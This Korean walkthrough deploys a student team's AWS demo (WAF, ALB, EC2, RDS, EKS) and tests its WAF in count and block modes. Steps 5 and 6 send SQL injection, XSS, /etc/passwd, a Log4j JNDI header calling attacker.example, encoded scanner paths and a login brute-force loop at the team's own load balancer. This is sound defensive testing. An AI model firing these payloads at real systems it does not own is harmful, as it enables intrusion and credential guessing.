# SafeTravel 3차 따라하기 가이드 (3조)

> **원본**: 멘토 저장소 [kimjhtlzk/hannctl_mentoring](https://github.com/kimjhtlzk/hannctl_mentoring/tree/main/team3-safetravel) 의 `team3-safetravel/GUIDE.md` (커밋 `ae0f0c0`). 아래 화면을 포함한 가이드 본문은 멘토가 작성했으며, 3조가 추가·수정한 부분에는 **[3조 추가]** 또는 **[3조 수정]** 을 표시했다.

이 문서의 명령을 **위에서부터 순서대로 AWS CloudShell 에 붙여 넣으면** 시나리오 전체를 재현할 수 있다. 무엇을, 왜 하는지는 [SCENARIO.md](SCENARIO.md) 에 있다. 아래 화면은 모두 이 가이드를 그대로 실행하며 찍은 실제 화면이다.

> **[3조 수정]** 아래 화면은 서버·데이터 보강(회원가입·로그인·앱 전용 DB 계정) 전에 찍은 것이라 메인 화면·검색 결과는 지금과 다를 수 있다.

## 진행 지도

| 단계 | 하는 일 | 담당 | 걸리는 시간 |
|---|---|---|---|
| [0](#0단계--준비) | 콘솔 로그인, CloudShell 열기, 파일 내려받기 | 전원 | 3분 |
| [1](#1단계--인프라-만들기-cloudformation) | 인프라 만들기 (CloudFormation) | ① ② | 13분 |
| [2](#2단계--eks-내부-구성) | EKS 내부 구성 (Deployment · Service · HPA) | ③ | 1분 |
| [3](#3단계--평상시-확인) | 평상시 확인 (메인 화면, 긴급 정보 화면) | 전원 | 3분 |
| [4](#4단계--재난-발생-접속-폭주와-자동-확장) | 재난 발생: 접속 폭주와 자동 확장 | ② ③ | 8분 |
| [5](#5단계--공격-재현과-탐지-waf-count) | 공격 재현과 탐지 (WAF Count) | ① ④ | 3분 |
| [6](#6단계--차단-waf-block) | 차단 (WAF Block) | ① ④ | 4분 |
| [6-1](#6-1단계--ioc-차단-선택) | [3조 추가] IOC 차단: SOC 가 찾은 공격 IP 를 WAF 차단 목록에 추가 (선택) | ① ④ | 2분 |
| [7](#7단계--장애-복구) | 장애 복구 (서버 · Pod) | ② ③ | 4분 |
| [8](#8단계--데이터-보호-확인) | 데이터 보호 확인 | ② | 1분 |
| [9](#9단계--전체-삭제) | 전체 삭제 | 전원 | 12분 |

담당: ① 네트워크·보안(손영서, 혜진) · ② 서버·데이터(박유진, 최성림) · ③ 컨테이너(김만수) · ④ SOC(최준일)

> 💰 리소스를 켜 두는 동안 **시간당 약 0.5달러**(약 700원)가 나간다. 시연이 끝나면 반드시 [9단계](#9단계--전체-삭제)로 모두 지운다.

---

## [3조 추가] 단계별 설명

흐름: 평소 정상 → 접속이 몰려도 자동 확장 → 공격 탐지와 차단 → 장애 복구 → 데이터 보호 확인

| 단계 | 하는 일 | 성공하면 보이는 것 |
|---|---|---|
| 0 | 프로젝트 AWS 계정의 CloudShell 에서 최신 파일을 받는다 | 파일 목록 |
| 1 | 스택 생성: 네트워크, WAF, ALB, EC2, RDS, EKS. 도메인·HTTPS 까지 하려면 `bash create-stack.sh`. **한 사람만** 실행하며, 그 사람이 처음 EKS 관리자가 된다 | `CREATE_COMPLETE` |
| 1 (DB 준비) | `bash db-setup.sh`: 테이블, 초기 데이터, 웹 서버 전용 DB 계정. 전용 계정은 DELETE·DROP 을 할 수 없다 | DB 준비 완료 |
| 2 | `bash eks-setup.sh`: 긴급 정보 Pod, HPA, 부하 발생기 | 긴급 정보 화면 연결 |
| 3 | 회원가입 → 로그인 → 체크리스트·검색, `/emergency/` 열기 | `DB 연결: 정상`, 새로고침하면 응답 서버 ID 가 바뀜 |
| 4 | 부하 발생기를 늘려 접속 폭주를 재현한다 | Pod 수와 EC2 서버 수 증가 |
| 5 | WAF **Count** 상태에서 SQL Injection, XSS, 로그인 반복 시도. SOC 가 WAF 로그 확인 | 요청은 통과하고 로그에 기록됨 |
| 6 | `WafMode` 를 `Block` 으로 업데이트 (6-1 은 공격 IP 차단, 선택) | 같은 공격이 `403` |
| 7 | EC2 서버 1대와 Pod 를 강제 종료 | 새 서버·Pod 가 자동 생성, 화면은 계속 응답 |
| 8 | DB 비공개, 웹 서버에서만 접속, 비밀번호는 Secrets Manager 에 있는지 확인 | 설정값 출력 |
| 9 | `bash cleanup.sh`. 직접 만든 **호스팅 영역과 인증서는 지우지 않는다** | 스택 자원과 도메인 A 레코드 삭제 |

② 서버·데이터가 설명할 부분: DB 준비, 4단계(서버 확장), 7단계(서버 장애), 8단계.

---

## 0단계 · 준비

1. **관리자 권한이 있는 사용자**로 AWS 콘솔에 로그인한다. IAM 역할과 EKS 를 만들 수 있어야 한다.
2. 오른쪽 위 리전을 **아시아 태평양(서울) ap-northeast-2** 로 바꾼다.
3. 위쪽 검색창 오른쪽의 **CloudShell 아이콘(`>_`)** 을 누른다. `~ $` 로 끝나는 터미널이 열린다. **이 가이드의 모든 명령은 이 CloudShell 에 입력한다.**

> **명령 입력 방법 (모든 단계 공통)**
> - 회색 상자 하나가 **한 번에 붙여 넣는 단위**다. 상자 오른쪽 위의 복사 버튼(⧉)을 누르거나 상자 안 내용을 전부 드래그해 복사한 뒤, CloudShell 을 한 번 클릭하고 `Ctrl + V`(Mac 은 `⌘ + V`)로 붙여 넣는다.
> - 상자가 두 줄 이상이면 아래와 같은 **Safe Paste** 확인 창이 뜬다. 붙여 넣을 내용이 맞는지 보고 **[Paste]** 를 누른다.
> - 붙여 넣은 뒤 마지막 줄이 실행되지 않고 커서만 깜박이면 **Enter** 를 한 번 누른다.
> - 상자가 여러 개로 나뉘어 있으면, 앞 상자의 실행이 끝나고 `team3-safetravel $` 가 다시 보이면 다음 상자를 붙여 넣는다.
>
> ![Safe Paste 확인 창](img/00-safe-paste.jpg)

4. 프로젝트 파일을 내려받는다.

```bash
# [3조 수정] 내려받는 주소를 3조 저장소로 변경
curl -L https://github.com/vitavincent402/SafeTravel-EKS/archive/refs/heads/main.tar.gz | tar xz --strip-components=1 --wildcards '*/team3-safetravel'
cd team3-safetravel
ls
```

**정상이면** 프롬프트가 `team3-safetravel $` 로 바뀌고 `cleanup.sh  create-stack.sh  db-reset.sh  db-setup.sh  eks-setup.sh  GUIDE.md  img  SCENARIO.md  stack.yaml` 이 보인다.

![파일 내려받기](img/00-download.jpg)

> CloudShell 은 20~30분 동안 **키보드 입력이 없으면** 연결이 끊긴다(명령이 실행 중이어도). 끊겼다면 CloudShell 을 다시 열고 아래 명령으로 이어서 진행한다. 이미 실행한 단계는 다시 하지 않아도 된다.
>
> ```bash
> cd ~/team3-safetravel && source ~/team3.env
> ```

---

## 1단계 · 인프라 만들기 (CloudFormation)

**담당** ① 네트워크·보안, ② 서버·데이터

`stack.yaml` 한 파일로 VPC, ALB, WAF, EC2 Auto Scaling, RDS, Secrets Manager, EKS 클러스터·노드 그룹을 한 번에 만든다. 모든 리소스에는 `Project=hannctl`, `hannctl:scenario=team3` 태그가 붙는다.

```bash
aws s3 cp stack.yaml s3://hannctl-team3-cfn-423333378996/stack.yaml   # 템플릿이 커서 S3 에 올려 쓴다
aws cloudformation create-stack --stack-name hannctl-team3 \
  --template-url https://hannctl-team3-cfn-423333378996.s3.ap-northeast-2.amazonaws.com/stack.yaml --capabilities CAPABILITY_NAMED_IAM \
  --tags Key=Project,Value=hannctl Key=hannctl:scenario,Value=team3
```

> 🔒 **[3조 추가] 선택: EKS API 허용 IP 지정.** 위 명령 그대로면 EKS API(kubectl) 공개 엔드포인트는 기존처럼 전체 허용(`0.0.0.0/0`)이다. 실행자와 ③ 컨테이너 담당의 CloudShell IP 만 허용하려면, 각자 `curl -s https://checkip.amazonaws.com` 으로 IP 를 확인한 뒤 위 명령에 아래 한 줄을 더해 실행한다. CloudShell IP 가 바뀌면 kubectl 이 막히니, 리허설에서 먼저 확인한다.
>
> ```bash
>   --parameters ParameterKey=EksApiAllowedCidrs,ParameterValue='"실행자IP/32,컨테이너담당IP/32"' \
> ```

> 🔒 **[3조 추가] 도메인·HTTPS 까지 연결하려면** (도메인과 인증서가 있는 프로젝트 계정) 위 명령 **대신** 아래를 실행한다. 인증서와 호스팅 영역 ID 를 계정에서 조회해 넣으므로 따로 입력할 값이 없다. EKS 허용 IP 를 지정하려면 앞에 `EKS_CIDRS="IP1/32,IP2/32"` 를 붙인다.
>
> ```bash
> bash create-stack.sh
> ```

**정상이면** `"StackId": "arn:aws:cloudformation:ap-northeast-2:…:stack/hannctl-team3/…"` 가 출력된다. 이것은 "만들기 시작했다"는 뜻이고, 실제 생성은 AWS 안에서 계속 진행된다.

![스택 생성 시작](img/01-create-stack.jpg)

만들어지는 과정은 콘솔에서 본다. 위쪽 검색창에 `CloudFormation` 을 입력해 들어간 뒤 **스택 → hannctl-team3 → 리소스** 탭을 열면, 43개 리소스가 하나씩 `CREATE_COMPLETE` 로 바뀌는 모습이 보인다. 가장 오래 걸리는 것은 **EKS 클러스터(EksCluster, 약 10분)** 와 **RDS(Db, 약 7분)** 이고, 둘은 동시에 만들어진다. 아래 화면은 시작 4분 뒤로, Db 가 아직 `CREATE_IN_PROGRESS` 다.

![스택 리소스 생성 중](img/01-cfn-progress.jpg)

CloudShell 로 돌아와 다 만들어질 때까지 기다린다(약 13분, 그동안 아무것도 출력되지 않는다).

```bash
aws cloudformation wait stack-create-complete --stack-name hannctl-team3 && echo "인프라 생성 완료"
```

**정상이면** `인프라 생성 완료` 가 출력된다. 콘솔의 스택 상태도 **CREATE_COMPLETE** 가 되고, **출력** 탭에 서비스 주소(`AlbUrl`) 등이 나온다.

![인프라 생성 완료](img/01-wait-done.jpg)

![스택 출력](img/01-cfn-outputs.jpg)

### [3조 추가] DB 준비 (필수, 스택을 만들 때마다 한 번)

**담당** ② 서버·데이터

```bash
bash db-setup.sh
```

테이블, 초기 데이터, 앱 전용 DB 계정(`safetravel_app`)을 만든다. 실행하는 사용자는 두 DB 비밀(`hannctl-team3-db`, `hannctl-team3-db-app`) 읽기와 SSM 포트 전달 권한이 필요하다.

**정상이면** 마지막에 `완료.` 가 출력된다. 이 단계 전에는 메인 화면에 `DB 연결: 실패` 가 보인다.

부하 시험 뒤 회원·로그인·체크 기록을 비우려면 `bash db-reset.sh` 를 실행한다(직접 가입한 계정도 지워진다).

---

## 2단계 · EKS 내부 구성

**담당** ③ 컨테이너

**어디서 하나** — EKS 노드(서버)에 따로 접속하지 않는다. 1단계와 **같은 CloudShell 창, 같은 `team3-safetravel` 폴더**에서 그대로 실행한다. 프롬프트가 `team3-safetravel $` 인지 확인한다(아니면 `cd ~/team3-safetravel`).

**무엇을 하나** — `eks-setup.sh` 가 차례로 다음을 한다.

1. `aws eks update-kubeconfig` 로 **CloudShell 의 kubectl 을 EKS 클러스터(`hannctl-team3-eks`)에 연결**한다. 이때부터 CloudShell 에서 치는 `kubectl` 명령은 모두 이 클러스터로 간다. 클러스터를 만든 사람(1단계를 실행한 사람)에게는 자동으로 관리자 권한이 있다.
2. 긴급 정보 화면을 위한 **Envoy Gateway · Namespace · ConfigMap(화면 파일) · Deployment · Service · HPA · PDB · 로그 수집기(fluent-bit)** 와 재난 재현용 **부하 발생기(loadgen, 평소 0개)** 를 만든다.
3. 노드 그룹을 ALB 의 긴급 정보 대상 그룹에 연결해, `/emergency/` 요청이 노드의 30080 포트로 들어오게 한다.
4. 메인 화면과 긴급 정보 화면이 200 으로 응답하는지 확인하고, 서비스 주소를 `~/team3.env` 에 저장한다.

```bash
bash eks-setup.sh
```

1분쯤 걸린다. 끝나서 `team3-safetravel $` 가 다시 보이면, 서비스 주소와 `waflog` 명령(5단계에서 사용)을 불러온다.

```bash
source ~/team3.env && echo $ALB
```

**정상이면** 다음이 보인다(아래 화면은 출력의 뒷부분).

- `[1/6]`~`[3/6]`: 노드 2대가 `Ready`, 리소스들이 `created`
- `[5/6]`: 대상 그룹 표에 노드 2대가 `30080 | healthy`
- `[6/6]`: `deployment.apps/emergency 2/2`, `service/emergency NodePort 80:30080/TCP`, HPA `MINPODS 2 MAXPODS 8 REPLICAS 2`, Pod 2개 `Running`
- `메인 화면 → HTTP 200`, `긴급 정보 화면 → HTTP 200`
- 마지막 줄에 서비스 주소 `http://hannctl-team3-alb-….ap-northeast-2.elb.amazonaws.com`

![EKS 내부 구성](img/02-eks-setup.jpg)

---

## 3단계 · 평상시 확인

**담당** 전원

`echo $ALB` 로 나온 주소를 **내 PC 의 브라우저 주소창**에 붙여 넣는다.

**메인 화면** — 출국 전 사용자가 보는 화면. **[3조 수정]** `DB 연결: 정상` 이 보여야 한다. 체크리스트와 여행지 안전 정보 검색은 회원가입 후 로그인하면 나타난다. 새로고침할 때마다 **응답한 서버**의 인스턴스 ID 가 바뀐다(ALB 가 두 서버에 번갈아 보냄).

![메인 화면](img/03-main.jpg)

**긴급 정보 화면** — 메인 화면의 빨간 버튼을 누르거나 주소 끝에 `/emergency/` 를 붙인다. 아래쪽 **이 화면을 보낸 Pod** 에 EKS 의 Pod 이름이 나온다.

![긴급 정보 화면](img/03-emergency.jpg)

CloudShell 에서도 같은 것을 확인할 수 있다.

```bash
for i in 1 2 3 4; do curl -s $ALB/ | grep -o 'i-[0-9a-f]*' | head -1; done
for i in 1 2 3 4; do curl -s $ALB/emergency/pod; done
```

**정상이면** 첫 명령은 EC2 인스턴스 ID 2개가, 두 번째 명령은 `emergency-…` Pod 이름 2개가 번갈아 나온다.

![요청 분배 확인](img/03-curl.jpg)

---

## 4단계 · 재난 발생: 접속 폭주와 자동 확장

**담당** ③ 컨테이너(Pod 확장), ② 서버·데이터(서버 확장)

지진 소식에 여행자와 가족이 몰리는 상황을 **부하 발생기**로 재현한다. 부하 발생기 Pod 3개가 긴급 정보 화면과 메인 화면에 쉬지 않고 요청을 보낸다.

> **[3조 수정]** `/health` 를 뺀 화면 요청(GET)마다 CPU 를 쓰는 부하용 계산이 있다. 아래 부하 발생기로 부하를 만든다. 12-10 시험에서는 EC2 웹 서버가 약 12분 만에 2대에서 4대로 늘었고, 부하를 멈춘 뒤 2대로 줄었다.

```bash
kubectl -n safetravel scale deploy loadgen --replicas=3
```

**정상이면** `deployment.apps/loadgen scaled`. 이어서 HPA 가 Pod 수를 바꾸는 모습을 실시간으로 본다.

```bash
kubectl -n safetravel get hpa emergency -w
```

`-w` 는 멈추지 않고 값이 바뀔 때마다 한 줄씩 새로 출력한다. **정상이면** 30초 안에 `cpu:` 값이 200~300% 로 치솟고, `REPLICAS` 가 **2 → 6 → 8** 로 늘어난다. Pod 가 늘어나 부하를 나눠 받으면 CPU 가 30% 대로 내려가고, Pod 수는 6~8개 사이에서 자리를 잡는다. 2~3분 지켜본 뒤 **`Ctrl + C`** 를 눌러 출력을 멈춘다(부하는 계속된다).

![HPA 가 Pod 를 늘리는 모습](img/04-hpa-watch.jpg)

```bash
kubectl -n safetravel get pods -l app=emergency -o wide
```

늘어난 Pod 들이 노드 2대(`NODE` 칸)에 나뉘어 `Running` 이다. `AGE` 가 짧은 Pod 가 HPA 가 새로 만든 것이다.

![늘어난 Pod](img/04-pods.jpg)

콘솔에서도 볼 수 있다. 검색창에 `EKS` → **클러스터 → hannctl-team3-eks → 리소스** 탭 → 아래쪽 Pods 목록의 이름 필터에 `emergency` 를 입력한다. 원래 있던 Pod 2개와 몇 분 전에 새로 생긴 Pod 들이 함께 보인다.

![EKS 콘솔의 Pod 목록](img/04-eks-console-pods.jpg)

이제 **EC2 웹 서버**를 본다. 서버는 CPU 평균 40% 를 넘는 상태가 몇 분 이어져야 늘어난다. 부하를 건 지 10분쯤 지나서 아래 명령을 실행한다(아직 2 이면 1분 뒤 다시 실행).

```bash
aws autoscaling describe-auto-scaling-groups --auto-scaling-group-names hannctl-team3-web-asg \
  --query 'AutoScalingGroups[0].{"목표":DesiredCapacity,"현재":length(Instances)}' --output table
```

**정상이면** 처음 `목표 2 / 현재 2` 에서, 부하를 건 지 약 10분 뒤 `목표` 가 **3**(부하가 더 크면 4)으로 바뀌고 `현재` 도 따라 늘어난다.

![서버 수 확인](img/04-asg-after.jpg)

콘솔의 **EC2 → Auto Scaling 그룹 → hannctl-team3-web-asg → 활동** 탭에서도 확인할 수 있다. "CPU 경보(AlarmHigh)가 울려 원하는 용량을 2 → 3 으로 바꿨다"는 기록이 남는다.

![Auto Scaling 활동 기록](img/04-asg-activity.jpg)

> **비교 포인트**: Pod 는 30초~1분 만에 2개에서 8개가 되었지만, 서버가 4대가 되기까지는 약 12분이 걸렸다. 접속이 가장 몰리는 긴급 정보 화면을 EKS 로 분리한 이유다.

확인이 끝나면 부하를 멈춘다.

```bash
kubectl -n safetravel scale deploy loadgen --replicas=0
```

**정상이면** `deployment.apps/loadgen scaled`. Pod 는 1~2분 뒤 2개로, 서버는 약 15분 뒤 2대로 자동으로 줄어든다. 기다리지 않고 다음 단계로 넘어가도 된다.

![부하 중지](img/04-load-stop.jpg)

---

## 5단계 · 공격 재현과 탐지 (WAF Count)

**담당** ① 네트워크·보안(공격 재현), ④ SOC(탐지)

처음 WAF 는 **Count 모드**다. 규칙에 걸린 요청을 기록만 하고 통과시킨다. 콘솔의 **WAF & Shield → Web ACLs**(리전: 서울) **→ hannctl-team3-waf → Rules** 탭을 보면 규칙 3개의 Action 이 모두 count 다.

**[3조 수정]** 3조가 규칙을 추가해 지금은 9개가 보인다. `IOC-BlockList`(항상 Block, 목록이 비어 있음), `AWS-IpReputation`(항상 Block), `All-RateLimit`(항상 Count)을 뺀 6개가 Count 다.

![WAF 규칙 - Count](img/05-waf-rules-count.jpg)

**SQL Injection · XSS** — 검색창에 DB 조작 문구와 스크립트를 넣는다. 이어서 **로그인 무차별 대입** — 같은 IP 에서 1초에 한 번씩 60번 로그인을 시도한다(약 1분, 끝날 때까지 출력이 없다).

```bash
curl -s -o /dev/null -w "SQL Injection → %{http_code}\n" "$ALB/search?q=%27%20OR%201%3D1--"
curl -s -o /dev/null -w "XSS → %{http_code}\n" "$ALB/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E"
```

**[3조 추가]** 파일 읽기 시도, 알려진 취약점 공격(Log4j), 스캐너 경로(`.env`, 인코딩 우회 포함)도 보낸다.

```bash
curl -s -o /dev/null -w "파일 읽기 → %{http_code}\n" "$ALB/search?q=%2Fetc%2Fpasswd"
curl -s -o /dev/null -w "Log4j → %{http_code}\n" -H 'X-Api-Version: ${jndi:ldap://attacker.example/a}' "$ALB/"
curl -s -o /dev/null -w "스캐너 .env → %{http_code}\n" "$ALB/%2eenv"
```

```bash
for i in $(seq 1 60); do curl -s -o /dev/null -w "%{http_code}\n" -X POST "$ALB/login" -d "user=admin&pw=guess$i"; sleep 1; done | sort | uniq -c
```

**[3조 추가]** 파일 읽기는 `401`(검색은 로그인 필요), Log4j 는 `200`(메인 화면), 스캐너 `.env` 는 `404`(없는 주소) — 모두 WAF 를 통과했다.

**[3조 수정] 정상이면** SQL Injection, XSS 모두 `401` — 공격 요청이 웹 서버까지 도달했고, 검색은 로그인해야 하므로 앱이 거부했다. 로그인은 `60 401` — 웹 서버가 60번 모두 "로그인 실패"를 응답했다. WAF 는 아무것도 막지 않았다.

![Count 모드 공격 결과](img/05-attack-count.jpg)

**SOC 탐지** — 1분쯤 지나면 WAF 로그가 CloudWatch Logs 에 쌓인다. 아래 `waflog` 도 **같은 CloudShell 에 입력**한다. 최근 10분 동안 WAF 규칙에 걸린 요청을 규칙·IP·주소별로 세어 주는 명령으로, 2단계의 `source ~/team3.env` 로 불러와 둔 것이다.

```bash
waflog
```

**정상이면** 다음과 같이 나온다(IP 는 CloudShell 의 공인 IP).

![SOC 탐지 결과](img/05-waflog-count.jpg)

- `Login-RateLimit` — 같은 IP 가 1분에 20번 넘게 로그인을 시도해 걸렸다. WAF 가 요청 수를 세는 데 시간이 걸려, 60번 중 기준을 넘긴 뒤의 20~40번 정도가 기록된다.
- `AWS-SQLiRules` — SQL Injection, `AWS-CommonRules` — XSS 를 탐지했다.
- **[3조 추가]** `AWS-LinuxRules` — 파일 읽기(`/etc/passwd`), `AWS-KnownBadInputs` — Log4j 공격 문자열, `Scanner-Paths` — `%2eenv`(인코딩한 `.env`)를 탐지했다.
- 모두 **탐지(COUNT)**: 걸렸지만 통과시켰다는 뜻이다. 이 결과가 차단을 결정하는 근거가 된다.

---

## 6단계 · 차단 (WAF Block)

**담당** ① 네트워크·보안(차단 전환), ④ SOC(차단 확인)

SOC 의 탐지 결과를 근거로 WAF 를 **Block 모드**로 바꾼다. 같은 템플릿에서 `WafMode` 값만 바꿔 스택을 업데이트한다(약 1분).

**[3조 수정]** 나머지 파라미터는 `UsePreviousValue=true` 로 넘긴다. 빼면 켜 둔 보강 설정과 EKS 허용 IP 가 기본값으로 돌아간다.

```bash
aws cloudformation update-stack --stack-name hannctl-team3 --use-previous-template \
  --capabilities CAPABILITY_NAMED_IAM --parameters ParameterKey=WafMode,ParameterValue=Block \
  $(for k in EksApiAllowedCidrs CertificateArn DomainName HostedZoneId EnableDbTls EnableDbEncryption EnableEbsEncryption EnableMultiAz; do echo "ParameterKey=$k,UsePreviousValue=true"; done)
aws cloudformation wait stack-update-complete --stack-name hannctl-team3 && echo "WAF 차단 모드 적용 완료"
```

**정상이면** `StackId` 가 출력되고, 1분쯤 뒤 `WAF 차단 모드 적용 완료` 가 나온다.

![Block 모드 전환](img/06-update-block.jpg)

콘솔의 Rules 탭을 새로고침하면 Action 이 바뀌어 있다(관리형 규칙은 `Use rule actions` = 규칙 그룹 원래 동작인 차단, 로그인 제한은 `Block`).

![WAF 규칙 - Block](img/06-waf-rules-block.jpg)

같은 공격을 다시 보내고, 정상 사용자의 화면도 확인한다(로그인 시도 때문에 약 1분 걸린다).

```bash
curl -s -o /dev/null -w "SQL Injection → %{http_code}\n" "$ALB/search?q=%27%20OR%201%3D1--"
curl -s -o /dev/null -w "XSS → %{http_code}\n" "$ALB/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E"
curl -s -o /dev/null -w "정상 검색 → %{http_code}\n" "$ALB/search?q=japan"
curl -s -o /dev/null -w "파일 읽기 → %{http_code}\n" "$ALB/search?q=%2Fetc%2Fpasswd"
curl -s -o /dev/null -w "Log4j → %{http_code}\n" -H 'X-Api-Version: ${jndi:ldap://attacker.example/a}' "$ALB/"
curl -s -o /dev/null -w "스캐너 .env → %{http_code}\n" "$ALB/%2eenv"
for i in $(seq 1 60); do curl -s -o /dev/null -w "%{http_code}\n" -X POST "$ALB/login" -d "user=admin&pw=guess$i"; sleep 1; done | sort | uniq -c
```

```bash
curl -s -o /dev/null -w "메인 화면 → %{http_code}\n" $ALB/
curl -s -o /dev/null -w "긴급 정보 → %{http_code}\n" $ALB/emergency/
```

**정상이면**

- SQL Injection, XSS → `403` (WAF 가 막아 웹 서버에 도달하지 않음)
- **[3조 추가]** 파일 읽기, Log4j, 스캐너 `.env` → `403`
- **[3조 수정]** 정상 검색 → `401` (WAF 는 통과, 로그인하지 않아 앱이 거부), 메인 화면·긴급 정보 → `200` (정상 사용자는 영향 없음)
- 로그인 시도 → 앞쪽 20~40번은 `401`, 그 뒤로는 `403`. WAF 가 "1분에 20번 초과"를 확인한 순간부터 그 IP 의 로그인 요청을 막는다.

![Block 모드 공격 결과](img/06-attack-block.jpg)

1분쯤 뒤 SOC 가 다시 확인한다. 이것도 같은 CloudShell 에 입력한다(최근 3분만 조회).

```bash
waflog 3
```

**정상이면** 같은 세 규칙이 이번에는 **차단(BLOCK)** 으로 나온다. **[3조 추가]** `AWS-LinuxRules`, `AWS-KnownBadInputs`, `Scanner-Paths` 도 BLOCK 으로 나온다.

![SOC 차단 확인](img/06-waflog-block.jpg)

---

## 6-1단계 · IOC 차단 (선택)

**[3조 추가]** · **담당** ① 네트워크·보안(차단), ④ SOC(공격 IP 확인)

SOC 가 WAF 로그에서 찾은 공격 IP(IOC)를 WAF 의 `IOC-BlockList` 규칙이 참조하는 IP 목록에 넣는다. 그다음부터 그 IP 의 **모든 요청**이 막힌다. 이 목록은 스택을 만들 때 비어 있으므로 5·6단계 결과에는 영향이 없다.

```bash
ID=$(aws cloudformation describe-stacks --stack-name hannctl-team3 --query "Stacks[0].Outputs[?OutputKey=='IocIpSetId'].OutputValue" --output text)
TOKEN=$(aws wafv2 get-ip-set --name hannctl-team3-ioc-block --scope REGIONAL --id $ID --query LockToken --output text)
aws wafv2 update-ip-set --name hannctl-team3-ioc-block --scope REGIONAL --id $ID --lock-token $TOKEN --addresses 공격IP/32
curl -s -o /dev/null -w "메인 화면 → %{http_code}\n" $ALB/
```

**정상이면** 공격 IP 에서 보낸 요청은 메인 화면까지 `403` 이다. 이 CloudShell 이 공격 IP 라면 이 창의 요청도 전부 `403` 이 된다.

확인이 끝나면 목록을 비운다(공유 IP 를 계속 막지 않도록).

```bash
TOKEN=$(aws wafv2 get-ip-set --name hannctl-team3-ioc-block --scope REGIONAL --id $ID --query LockToken --output text)
aws wafv2 update-ip-set --name hannctl-team3-ioc-block --scope REGIONAL --id $ID --lock-token $TOKEN --addresses '[]'
```

> **[3조 추가]** 원본에 더한 보안 항목: WAF 규칙 `IOC-BlockList`·`AWS-IpReputation`(항상 Block), `AWS-KnownBadInputs`·`AWS-LinuxRules`(WafMode 를 따름, OWASP Top 10:2025 중 WAF 로 막을 수 있는 항목 보강), `Scanner-Paths`(`/.env`·`/.git`·`/phpmyadmin`, 인코딩 우회 대비, WafMode 를 따름), `Login-RateLimit` 에 `/signup` 포함(봇 대량 가입), `All-RateLimit`(같은 IP 1분 300회 초과 관찰, 항상 Count, 부하 발생기 NAT IP 제외), VPC Flow Logs(거부된 접속만, `/hannctl/team3/vpc-flow-logs`), WAF 로그의 `cookie`·`authorization` 헤더 가림(로그인 세션 값이 로그에 남지 않음), EKS API 허용 IP 파라미터. SOC 대시보드에는 새 규칙 이름이 나타날 수 있다.

---

## 7단계 · 장애 복구

**담당** ② 서버·데이터(서버 장애), ③ 컨테이너(Pod 장애)

**서버 장애** — 웹 서버 한 대를 강제로 종료하고, 그동안 메인 화면이 계속 응답하는지 1초마다 확인한다(30초).

```bash
VICTIM=$(aws autoscaling describe-auto-scaling-groups --auto-scaling-group-names hannctl-team3-web-asg \
  --query 'AutoScalingGroups[0].Instances[0].InstanceId' --output text)
aws ec2 terminate-instances --instance-ids $VICTIM --query 'TerminatingInstances[0].CurrentState.Name' --output text
for i in $(seq 1 30); do printf '%s ' "$(curl -s -m 3 -o /dev/null -w '%{http_code}' $ALB/)"; sleep 1; done; echo
```

**정상이면** `shutting-down` 다음에 응답 코드 30개가 한 줄로 나온다. 거의 모두 `200` 이고, 종료 직후 몇 초 동안만 `502`(또는 `000` = 응답 없음)가 한두 번 섞인다. ALB 가 5초마다 상태 검사를 해서 죽은 서버를 알아채기 전까지 그 서버로 간 요청만 실패한 것이다. 그 뒤로는 남은 서버가 모두 응답한다.

![서버 강제 종료 중 응답](img/07-terminate.jpg)

1~2분 뒤 Auto Scaling 이 서버 수를 다시 맞췄는지 확인한다.

```bash
aws autoscaling describe-scaling-activities --auto-scaling-group-name hannctl-team3-web-asg \
  --max-items 2 --query 'Activities[].[StatusCode,Description]' --output table
```

**정상이면** 아래 줄에 `Terminating EC2 instance: (종료한 ID)`, 위 줄에 `Launching a new EC2 instance: (새 ID)` 가 보인다(최근 기록이 위).

![서버 자동 교체](img/07-asg-replace.jpg)

**Pod 장애** — 긴급 정보 Pod 하나를 지운다.

```bash
kubectl -n safetravel delete $(kubectl -n safetravel get pods -l app=emergency -o name | head -1)
kubectl -n safetravel get pods -l app=emergency
```

**정상이면** 지운 Pod 이름이 `deleted` 로 나오고, 목록에는 `AGE` 가 몇 초인 새 Pod 가 이미 `Running` 이다. Deployment 가 Pod 개수를 지키기 위해 바로 새로 만든 것이다.

![Pod 자동 재생성](img/07-pod-delete.jpg)

---

## 8단계 · 데이터 보호 확인

**담당** ② 서버·데이터

```bash
aws rds describe-db-instances --db-instance-identifier hannctl-team3-db \
  --query 'DBInstances[0].{"인터넷공개":PubliclyAccessible,"서브넷그룹":DBSubnetGroup.DBSubnetGroupName}' --output table
aws ec2 describe-security-groups --filters Name=group-name,Values=hannctl-team3-db-sg,hannctl-team3-web-sg \
  --query 'SecurityGroups[].{"이름":GroupName,"ID":GroupId,"허용포트":IpPermissions[0].FromPort,"허용출발지":IpPermissions[0].UserIdGroupPairs[0].GroupId}' --output table
aws secretsmanager describe-secret --secret-id hannctl-team3-db --query '{"이름":Name,"설명":Description}' --output table
# [3조 추가] 웹 서버가 쓰는 앱 전용 계정 비밀
aws secretsmanager describe-secret --secret-id hannctl-team3-db-app --query '{"이름":Name}' --output table
```

**정상이면**

- RDS `인터넷공개` 가 `False`, 서브넷그룹이 `hannctl-team3-db-subnets` (인터넷 경로가 없는 DB 서브넷)
- `hannctl-team3-db-sg` 의 **허용출발지**가 `hannctl-team3-web-sg` 의 **ID** 와 같다 → 웹 서버만 DB(3306)에 접속할 수 있다
- `hannctl-team3-web-sg` 는 80 포트만, 그것도 ALB 보안 그룹에서 온 요청만 허용한다(SSH 22 없음)
- 비밀값은 이름과 설명만 보이고 비밀번호는 출력되지 않는다

![데이터 보호 확인](img/08-data-protect.jpg)

---

## 9단계 · 전체 삭제

**담당** 전원 (마지막에 한 명이 실행)

```bash
bash cleanup.sh
```

노드 그룹과 ALB 의 연결을 풀고, CloudFormation 스택을 지운 뒤(약 12분, 30초마다 진행 상황이 출력된다), 남은 리소스가 없는지 확인한다.

![삭제 시작](img/09-cleanup-start.jpg)

**정상이면** 마지막에 모든 항목이 `0개` 이고 `모든 리소스가 삭제되었습니다. 더 이상 요금이 나가지 않습니다.` 가 출력된다.

![삭제 완료](img/09-cleanup-done.jpg)

> 삭제 중에 CloudShell 연결이 끊겨도 스택 삭제는 AWS 안에서 계속된다. CloudShell 을 다시 열고 `cd ~/team3-safetravel && bash cleanup.sh` 를 한 번 더 실행하면 남은 확인까지 마친다.

---

## 자동 운영 (선택)

